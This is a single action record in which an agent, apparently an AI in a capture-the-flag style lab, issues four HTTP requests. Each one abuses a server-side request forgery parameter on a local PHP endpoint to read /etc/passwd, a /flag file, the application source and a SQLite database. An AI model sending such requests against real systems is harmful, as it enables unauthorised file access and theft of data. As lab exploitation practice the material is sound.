# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"proc_data_passwd","params":{"form":{"url":"http://127.0.0.1:4455/sku_process?data=/etc/passwd"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"用文件路径作为 data 探测本地文件读取","tool_name":"do_http_request"},{"identifier":"proc_data_flag","params":{"form":{"url":"http://127.0.0.1:4455/sku_process?data=/flag"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"直读 /flag","tool_name":"do_http_request"},{"identifier":"proc_data_source","params":{"form":{"url":"http://127.0.0.1:4455/sku_process?data=/var/www/html/sku_url.php"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"读取 PHP 源码确认校验逻辑","tool_name":"do_http_request"},{"identifier":"proc_data_db","params":{"form":{"url":"http://127.0.0.1:4455/sku_process?data=/var/db/sku.db"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"尝试读取 /var/db 下的 SQLite 数据库","tool_name":"do_http_request"}],"identifier":"ssrf_process_path_traversal"}
```

